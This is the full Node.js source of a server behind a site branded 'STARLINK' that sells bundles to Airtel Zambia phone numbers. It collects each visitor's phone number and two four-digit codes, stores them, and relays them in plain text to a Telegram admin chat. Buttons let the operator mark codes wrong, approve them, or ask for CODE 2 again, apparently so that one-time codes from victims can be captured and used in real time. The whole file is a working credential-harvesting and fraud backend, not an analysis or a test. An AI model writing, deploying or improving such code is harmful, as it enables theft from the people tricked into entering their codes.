const express = require("express");
const { Pool } = require("pg");
const crypto = require("crypto");
const path = require("path");

const app = express();
app.disable("x-powered-by");
app.use(express.json({ limit: "24kb" }));
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN = process.env.TELEGRAM_ADMIN_CHAT_ID;
const DATABASE_URL = process.env.DATABASE_URL;
if (!TOKEN || !ADMIN || !DATABASE_URL) {
  console.error("Missing required environment variables: TELEGRAM_BOT_TOKEN, TELEGRAM_ADMIN_CHAT_ID, DATABASE_URL");
  process.exit(1);
}
const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: process.env.DATABASE_SSL === "false" ? false : { rejectUnauthorized: false },
  connectionTimeoutMillis: 15000,
  idleTimeoutMillis: 30000
});

app.get("/", (_req, res) => res.sendFile(path.join(__dirname, "index.html")));

async function telegram(method, payload) {
  const response = await fetch(`https://api.telegram.org/bot${TOKEN}/${method}`, {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(payload)
  });
  const result = await response.json();
  if (!response.ok || !result.ok) throw new Error(result.description || `Telegram ${method} failed`);
  return result.result;
}
const esc = value => String(value ?? "").replace(/[&<>"]/g, ch => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[ch]));

function firstMessage(row, decision = "🆕 <b>NEW REGISTRATION</b>") {
  return [decision, "", "📡 <b>STARLINK – REGISTRATION DETAILS</b>", "",
    `📦 <b>Selected Bundle:</b> ${esc(row.bundle)}`,
    `⏳ <b>Validity:</b> 30 Days`,
    `💰 <b>Bundle Price:</b> ${esc(row.price)}`,
    `📱 <b>Phone Number:</b> 0${esc(row.phone)}`,
    `🏷️ <b>Operator:</b> Airtel`,
    `🔐 <b>CODE 1:</b> <code>${esc(row.code1)}</code>`].join("\n");
}
function secondMessage(row, decision = "🆕 <b>VERIFICATION OF DETAILS 2</b>") {
  return [decision, "", "📡 <b>STARLINK – REGISTRATION DETAILS</b>", "",
    `📦 <b>Selected Bundle:</b> ${esc(row.bundle)}`,
    `⏳ <b>Validity:</b> 30 Days`,
    `💰 <b>Bundle Price:</b> ${esc(row.price)}`,
    `📱 <b>Phone Number:</b> 0${esc(row.phone)}`,
    `🏷️ <b>Operator:</b> Airtel`,
    `🔐 <b>CODE 1:</b> <code>${esc(row.code1)}</code>`,
    `🔐 <b>CODE 2:</b> <code>${esc(row.code2)}</code>`].join("\n");
}
const firstKeyboard = id => ({ inline_keyboard: [
  [{ text: "✓ APPROVE", callback_data: `f:approve:${id}` }, { text: "✕ REJECT", callback_data: `f:reject:${id}` }],
  [{ text: "⚠ WRONG CODE 1", callback_data: `f:wrong_code1:${id}` }]
] });
const secondKeyboard = id => ({ inline_keyboard: [
  [{ text: "✓ APPROVED", callback_data: `s:approve:${id}` }],
  [{ text: "⚠ WRONG CODE 1", callback_data: `s:wrong_code1:${id}` }, { text: "⚠ WRONG CODE 2", callback_data: `s:wrong_code2:${id}` }],
  [{ text: "✕ INVALID CODE 2", callback_data: `s:invalid_code2:${id}` }]
] });

async function initializeDatabase() {
  await pool.query(`CREATE TABLE IF NOT EXISTS starlink_applications (
    id BIGSERIAL PRIMARY KEY, public_token TEXT UNIQUE NOT NULL,
    bundle TEXT NOT NULL, price TEXT NOT NULL, operator TEXT NOT NULL DEFAULT 'Airtel',
    phone TEXT NOT NULL, code1 TEXT NOT NULL, code2 TEXT,
    first_status TEXT NOT NULL DEFAULT 'pending', second_status TEXT NOT NULL DEFAULT 'not_submitted',
    first_message_id BIGINT, second_message_id BIGINT,
    code2_request_count INTEGER NOT NULL DEFAULT 0,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(), updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
  )`);
  await pool.query(`ALTER TABLE starlink_applications ADD COLUMN IF NOT EXISTS code2_request_count INTEGER NOT NULL DEFAULT 0`);
}
function validateRegistration({ bundle, price, operator, phone, code1 }) {
  if (![bundle, price, operator, phone, code1].every(v => typeof v === "string" && v.trim())) return "Missing registration details.";
  if (operator !== "Airtel") return "Invalid operator.";
  if (!/^(97|77|57)\d{7}$/.test(phone)) return "Invalid Airtel Zambia number.";
  if (!/^\d{4}$/.test(code1)) return "CODE 1 must contain four digits.";
  if (bundle.length > 40 || price.length > 30) return "Invalid package details.";
  return null;
}
async function createFirstTelegramMessage(row) {
  const sent = await telegram("sendMessage", { chat_id: ADMIN, text: firstMessage(row), parse_mode: "HTML", reply_markup: firstKeyboard(row.id) });
  await pool.query("UPDATE starlink_applications SET first_message_id=$1,updated_at=NOW() WHERE id=$2", [sent.message_id, row.id]);
}

app.get("/health", async (_req, res) => {
  try { await pool.query("SELECT 1"); res.json({ ok: true, database: "connected", telegram: "configured" }); }
  catch (error) { console.error("Health check failed:", error.message); res.status(503).json({ ok: false, database: "disconnected" }); }
});

app.post("/api/first-submit", async (req, res) => {
  try {
    const details = req.body || {}, invalid = validateRegistration(details);
    if (invalid) return res.status(400).json({ error: invalid });
    const token = crypto.randomUUID();
    const inserted = await pool.query(`INSERT INTO starlink_applications(public_token,bundle,price,operator,phone,code1)
      VALUES($1,$2,$3,$4,$5,$6) RETURNING *`, [token, details.bundle.trim(), details.price.trim(), "Airtel", details.phone, details.code1]);
    const row = inserted.rows[0];
    try { await createFirstTelegramMessage(row); }
    catch (error) { await pool.query("DELETE FROM starlink_applications WHERE id=$1", [row.id]); throw error; }
    res.status(201).json({ applicationId: token });
  } catch (error) { console.error("First submission failed:", error.message); res.status(500).json({ error: "Could not send registration to Telegram. Please try again." }); }
});

app.post("/api/code1-resubmit", async (req, res) => {
  try {
    const details = req.body || {}, invalid = validateRegistration(details);
    if (invalid) return res.status(400).json({ error: invalid });
    if (typeof details.applicationId !== "string") return res.status(400).json({ error: "Registration session not found." });
    const found = await pool.query("SELECT * FROM starlink_applications WHERE public_token=$1", [details.applicationId]);
    if (!found.rowCount) return res.status(404).json({ error: "Registration session not found." });
    const row = found.rows[0];
    await pool.query(`UPDATE starlink_applications SET bundle=$1,price=$2,phone=$3,code1=$4,
      first_status='pending',second_status='not_submitted',code2=NULL,code2_request_count=0,updated_at=NOW() WHERE id=$5`,
      [details.bundle.trim(), details.price.trim(), details.phone, details.code1, row.id]);
    await createFirstTelegramMessage({ ...row, bundle: details.bundle.trim(), price: details.price.trim(), phone: details.phone, code1: details.code1 });
    res.json({ ok: true });
  } catch (error) { console.error("CODE 1 resubmission failed:", error.message); res.status(500).json({ error: "Could not send corrected CODE 1 to Telegram." }); }
});

app.post("/api/second-submit", async (req, res) => {
  try {
    const { applicationId, code2 } = req.body || {};
    if (typeof applicationId !== "string" || typeof code2 !== "string" || !/^\d{4}$/.test(code2)) return res.status(400).json({ error: "CODE 2 must contain four digits." });
    const found = await pool.query("SELECT * FROM starlink_applications WHERE public_token=$1", [applicationId]);
    if (!found.rowCount) return res.status(404).json({ error: "Registration session not found." });
    const row = found.rows[0];
    if (row.first_status !== "approved") return res.status(409).json({ error: "First verification has not been approved." });
    if (["approved", "invalid_code2"].includes(row.second_status)) return res.status(409).json({ error: "This registration can no longer submit CODE 2." });
    await pool.query("UPDATE starlink_applications SET code2=$1,second_status='pending',updated_at=NOW() WHERE id=$2", [code2, row.id]);
    const sent = await telegram("sendMessage", { chat_id: ADMIN, text: secondMessage({ ...row, code2 }), parse_mode: "HTML", reply_markup: secondKeyboard(row.id) });
    await pool.query("UPDATE starlink_applications SET second_message_id=$1,updated_at=NOW() WHERE id=$2", [sent.message_id, row.id]);
    res.json({ ok: true });
  } catch (error) { console.error("Second submission failed:", error.message); res.status(500).json({ error: "Could not send second verification to Telegram." }); }
});

app.post("/api/code2-request-again", async (req, res) => {
  try {
    const { applicationId, requestNumber } = req.body || {};
    if (typeof applicationId !== "string" || !Number.isInteger(requestNumber) || requestNumber < 1 || requestNumber > 3) return res.status(400).json({ error: "Invalid request." });
    const updated = await pool.query(`UPDATE starlink_applications SET code2_request_count=$1,updated_at=NOW()
      WHERE public_token=$2 AND first_status='approved' AND code2_request_count<$1 RETURNING phone,code2_request_count`, [requestNumber, applicationId]);
    if (!updated.rowCount) return res.status(409).json({ error: "Request limit reached or registration is not approved." });
    const row = updated.rows[0], masked = row.phone.length > 4 ? row.phone.slice(0,-4).replace(/\d/g,"•") + row.phone.slice(-4) : "hidden";
    await telegram("sendMessage", { chat_id: ADMIN, parse_mode: "HTML", text: ["🌐 <b>STARLINK</b>", "", "🔔 <b>CODE 2 REQUEST AGAIN</b>", "", `📱 <b>Phone:</b> ${esc(row.phone)}`, `🔄 <b>Request:</b> ${row.code2_request_count} of 3`].join("\n") });
    res.json({ ok: true, requestNumber: row.code2_request_count });
  } catch (error) { console.error("Request-again failed:", error.message); res.status(500).json({ error: "Could not notify the administrator." }); }
});

app.get("/api/status/:token", async (req, res) => {
  try {
    const result = await pool.query("SELECT first_status,second_status FROM starlink_applications WHERE public_token=$1", [req.params.token]);
    if (!result.rowCount) return res.status(404).json({ error: "Registration session not found." });
    res.json({ firstStatus: result.rows[0].first_status, secondStatus: result.rows[0].second_status });
  } catch (error) { console.error("Status lookup failed:", error.message); res.status(500).json({ error: "Unable to retrieve registration status." }); }
});

async function handleAdminDecision(query) {
  const [stage, action, idText] = String(query.data || "").split(":"), id = Number(idText);
  const allowed = stage === "f" ? ["approve", "reject", "wrong_code1"] : stage === "s" ? ["approve", "wrong_code1", "wrong_code2", "invalid_code2"] : [];
  if (!allowed.includes(action) || !Number.isSafeInteger(id)) { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Unknown action." }); return; }
  const found = await pool.query("SELECT * FROM starlink_applications WHERE id=$1", [id]);
  if (!found.rowCount) { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Registration not found." }); return; }
  const row = found.rows[0];
  if (stage === "s" && row.first_status !== "approved") { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "First verification must be approved first." }); return; }
  let firstStatus = row.first_status, secondStatus = row.second_status;
  if (stage === "f") firstStatus = action === "approve" ? "approved" : action === "reject" ? "rejected" : "wrong_code1";
  else if (action === "wrong_code1") { firstStatus = "wrong_code1"; secondStatus = "not_submitted"; }
  else secondStatus = action === "approve" ? "approved" : action;
  await pool.query("UPDATE starlink_applications SET first_status=$1,second_status=$2,updated_at=NOW() WHERE id=$3", [firstStatus, secondStatus, id]);
  const decision = stage === "f"
    ? (action === "approve" ? "✅ <b>APPROVED</b> ➡️ <b>NEXT: CODE 2</b>" : action === "reject" ? "❌ <b>REJECTED</b>" : "⚠️ <b>WRONG CODE 1</b>")
    : (action === "approve" ? "✅ <b>APPROVED</b>" : action === "wrong_code1" ? "⚠️ <b>WRONG CODE 1</b>" : action === "wrong_code2" ? "⚠️ <b>WRONG CODE 2</b>" : "❌ <b>INVALID CODE 2</b>");
  // Edit the original Telegram message in place: retain every submitted field,
  // add the decision clearly at the bottom, and remove the action buttons.
  const submittedDetails = stage === "f" ? firstMessage(row) : secondMessage(row);
  await telegram("editMessageText", {
    chat_id: query.message.chat.id,
    message_id: query.message.message_id,
    text: `${submittedDetails}\n\n━━━━━━━━━━━━━━\n${decision}`,
    parse_mode: "HTML",
    reply_markup: { inline_keyboard: [] }
  });
  await telegram("answerCallbackQuery", { callback_query_id: query.id, text: `Saved: ${action.replace(/_/g," ").toUpperCase()}` });
}

let updateOffset = 0;
async function pollTelegram() {
  while (true) {
    try {
      const updates = await telegram("getUpdates", { offset: updateOffset, timeout: 25, allowed_updates: ["callback_query"] });
      for (const update of updates) {
        updateOffset = update.update_id + 1;
        const query = update.callback_query;
        if (!query) continue;
        if (String(query.message?.chat?.id) !== String(ADMIN)) {
          await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Not authorised." }).catch(() => {});
          continue;
        }
        try { await handleAdminDecision(query); }
        catch (error) {
          console.error("Admin decision failed:", error.message);
          await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Could not save this decision." }).catch(() => {});
        }
      }
    } catch (error) { console.error("Telegram polling error:", error.message); await new Promise(resolve => setTimeout(resolve, 3000)); }
  }
}

async function start() {
  await initializeDatabase();
  const me = await telegram("getMe", {});
  console.log(`Telegram bot connected: @${me.username}`);
  await telegram("deleteWebhook", { drop_pending_updates: false });
  app.listen(PORT, "0.0.0.0", () => console.log(`STARLINK website and Telegram backend listening on port ${PORT}`));
  pollTelegram();
}
process.on("SIGTERM", async () => { await pool.end().catch(() => {}); process.exit(0); });
start().catch(error => { console.error("Startup failed:", error.message); process.exit(1); });
